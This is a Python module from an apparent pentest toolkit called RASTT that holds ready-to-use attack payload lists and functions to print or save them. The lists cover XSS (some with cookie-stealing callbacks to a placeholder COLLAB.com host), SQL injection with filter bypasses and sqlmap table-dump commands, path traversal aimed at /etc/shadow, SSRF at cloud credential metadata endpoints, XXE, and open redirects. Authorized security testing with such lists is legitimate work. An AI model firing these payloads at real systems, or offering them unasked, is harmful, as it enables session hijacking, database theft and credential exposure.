"""RASTT - Payload collections for authorized testing"""

from modules.colors import C, section, cmd, warn

# ── XSS ─────────────────────────────────────────────────────────────────────

XSS_BASIC = [
    "<script>alert(document.domain)</script>",
    "'><script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<iframe src='javascript:alert(1)'>",
    "javascript:alert(document.domain)",
]

XSS_STORED = [
    "<script>fetch('https://COLLAB.com?c='+document.cookie)</script>",
    "<img src=x onerror=\"new Image().src='https://COLLAB.com/x?c='+document.cookie\">",
    "<svg onload=\"fetch('https://COLLAB.com?d='+document.domain)\">",
    "<script>navigator.sendBeacon('https://COLLAB.com',document.cookie)</script>",
]

XSS_DOM = [
    "#<img src=x onerror=alert(1)>",
    "#<svg onload=alert(1)>",
    "javascript:alert(1)",
]

XSS_WAF_BYPASS = [
    "<ScRiPt>alert(1)</ScRiPt>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
    "<svg/onload=&#97;&#108;&#101;&#114;&#116;(1)>",
    "<script>\\u0061lert(1)</script>",
    "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
    "<<script>alert(1)//<</script>",
    "<math><mtext></table></math><svg onload=alert(1)>",
]

XSS_POLYGLOT = [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
]

# ── SQLi ─────────────────────────────────────────────────────────────────────

SQLI_BASIC = [
    "'",
    "''",
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "\" OR 1=1--",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
]

SQLI_ERROR = {
    "MySQL": [
        "' AND extractvalue(1,concat(0x7e,version()))--",
        "' AND updatexml(1,concat(0x7e,(SELECT version())),1)--",
        "' AND (SELECT 1 FROM(SELECT COUNT(*),concat(version(),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    ],
    "MSSQL": [
        "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
        "'; WAITFOR DELAY '0:0:5'--",
    ],
    "PostgreSQL": [
        "' AND 1=cast(version() as int)--",
        "'; SELECT pg_sleep(5)--",
    ],
}

SQLI_BLIND_BOOLEAN = [
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND substring(version(),1,1)='5'--",
    "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
]

SQLI_TIME_BASED = [
    "' AND SLEEP(5)--",
    "' AND SLEEP(5)#",
    "'; WAITFOR DELAY '0:0:5'--",
    "' AND pg_sleep(5)--",
    "' OR SLEEP(5)--",
]

SQLI_UNION = [
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT 1,version(),3--",
    "' UNION SELECT 1,database(),3--",
    "' UNION SELECT 1,user(),3--",
    "' UNION SELECT 1,table_name,3 FROM information_schema.tables--",
    "' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'--",
]

SQLI_WAF_BYPASS = [
    "/*!50000SELECT*/",
    "%27%20OR%201%3D1--",
    "' /*!OR*/ 1=1--",
    "'/**/OR/**/1=1--",
    "' %09OR%091=1--",
    "1'/**/UNION/**/SELECT/**/NULL--",
]

SQLI_SQLMAP = [
    "sqlmap -u 'URL' --dbs --batch",
    "sqlmap -u 'URL' --dbs --batch --level=5 --risk=3",
    "sqlmap -r burp_request.txt --dbs --batch",
    "sqlmap -u 'URL' --data='POST_BODY' --dbs --batch",
    "sqlmap -u 'URL' --cookie='SESSION=xxx' --dbs --batch",
    "sqlmap -u 'URL' --tamper=space2comment,between --dbs --batch",
    "sqlmap -u 'URL' -D dbname -T users -C user,password --dump --batch",
]

# ── Path Traversal ────────────────────────────────────────────────────────────

PATH_TRAVERSAL = {
    "Linux": [
        "../../../../etc/passwd",
        "../../../../etc/shadow",
        "/proc/self/environ",
        "/proc/self/cmdline",
        "../../../../var/log/apache2/access.log",
        "../../../../var/log/nginx/access.log",
    ],
    "Windows": [
        "../../../../windows/win.ini",
        "../../../../windows/system32/drivers/etc/hosts",
        "..\\..\\..\\..\\windows\\win.ini",
    ],
    "Encoded": [
        "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
        "..%252F..%252Fetc%252Fpasswd",
        "....//....//etc/passwd",
        "%2e%2e%2fetc%2fpasswd",
        "%252e%252e%252fetc%252fpasswd",
    ],
    "Null byte": [
        "../../../../etc/passwd%00",
        "../../../../etc/passwd%00.jpg",
    ],
}

# ── SSRF ──────────────────────────────────────────────────────────────────────

SSRF_PAYLOADS = [
    "http://127.0.0.1/",
    "http://localhost/",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://100.100.100.200/latest/meta-data/",
    "http://[::1]/",
    "http://0.0.0.0/",
    "dict://127.0.0.1:6379/",
    "file:///etc/passwd",
]

# ── XXE ───────────────────────────────────────────────────────────────────────

XXE_PAYLOADS = [
    '<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<root><data>&xxe;</data></root>',
    '<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://COLLAB.com/ssrf">]>\n<foo>&xxe;</foo>',
]

OPEN_REDIRECT = [
    "/redirect?url=https://evil.com",
    "/redirect?next=https://evil.com",
    "//evil.com",
    "/%09/evil.com",
    "/\\evil.com",
]

# ── Display functions ─────────────────────────────────────────────────────────

def show_xss_payloads():
    section("XSS PAYLOAD GENERATOR")
    for cat, payloads in [("Basic/Reflected", XSS_BASIC), ("Stored (OOB callback)", XSS_STORED),
                           ("DOM-based", XSS_DOM), ("WAF Bypass", XSS_WAF_BYPASS), ("Polyglot", XSS_POLYGLOT)]:
        print(f"\n  {C.BOLD}{C.YELLOW}[ {cat} ]{C.RESET}")
        for p in payloads:
            print(f"  {C.CYAN}→{C.RESET} {p}")
    print(f"\n  {C.BOLD}Automation tools:{C.RESET}")
    cmd("dalfox url 'https://TARGET/search?q=FUZZ'")
    cmd("python3 XSStrike/xsstrike.py -u 'https://TARGET/search?q=test'")
    cmd("echo 'https://TARGET/page?q=FUZZ' | kxss")
    warn("Replace COLLAB.com with your Burp Collaborator or interactsh URL")

def show_sqli_payloads():
    section("SQL INJECTION PAYLOAD GENERATOR")
    for cat, payloads in [("Basic Detection", SQLI_BASIC), ("Error-Based MySQL", SQLI_ERROR["MySQL"]),
                           ("Error-Based MSSQL", SQLI_ERROR["MSSQL"]), ("Boolean Blind", SQLI_BLIND_BOOLEAN),
                           ("Time-Based Blind", SQLI_TIME_BASED), ("UNION-Based", SQLI_UNION),
                           ("WAF Bypass", SQLI_WAF_BYPASS)]:
        print(f"\n  {C.BOLD}{C.YELLOW}[ {cat} ]{C.RESET}")
        for p in payloads:
            print(f"  {C.CYAN}→{C.RESET} {p}")
    print(f"\n  {C.BOLD}SQLMap commands:{C.RESET}")
    for c in SQLI_SQLMAP:
        cmd(c)

def show_traversal_payloads():
    section("PATH TRAVERSAL PAYLOADS")
    for cat, payloads in PATH_TRAVERSAL.items():
        print(f"\n  {C.BOLD}{C.YELLOW}[ {cat} ]{C.RESET}")
        for p in payloads:
            print(f"  {C.CYAN}→{C.RESET} {p}")
    cmd("dotdotpwn -m http -h TARGET -o unix")
    cmd("ffuf -u 'https://TARGET/file?name=FUZZ' -w traversal_wordlist.txt")

def show_ssrf_payloads():
    section("SSRF PAYLOADS")
    for p in SSRF_PAYLOADS:
        print(f"  {C.CYAN}→{C.RESET} {p}")
    warn("Use Burp Collaborator or interactsh for OOB detection")

def show_xxe_payloads():
    section("XXE PAYLOADS")
    for i, p in enumerate(XXE_PAYLOADS, 1):
        print(f"\n  {C.BOLD}{C.YELLOW}[ Payload {i} ]{C.RESET}")
        print(f"{C.DIM}{p}{C.RESET}")

def save_payloads(category, outfile):
    import os
    mapping = {
        "xss_basic":    XSS_BASIC,
        "xss_stored":   XSS_STORED,
        "xss_waf":      XSS_WAF_BYPASS,
        "sqli_basic":   SQLI_BASIC,
        "sqli_time":    SQLI_TIME_BASED,
        "sqli_union":   SQLI_UNION,
        "sqli_waf":     SQLI_WAF_BYPASS,
        "traversal":    [p for pl in PATH_TRAVERSAL.values() for p in pl],
        "ssrf":         SSRF_PAYLOADS,
        "open_redirect":OPEN_REDIRECT,
    }
    from modules.colors import success, error, info
    if category in mapping:
        os.makedirs(os.path.dirname(outfile) if os.path.dirname(outfile) else ".", exist_ok=True)
        with open(outfile, "w") as f:
            f.write("\n".join(mapping[category]))
        success(f"Saved {len(mapping[category])} payloads → {outfile}")
    else:
        error(f"Unknown category: {category}")
        info(f"Available: {', '.join(mapping.keys())}")
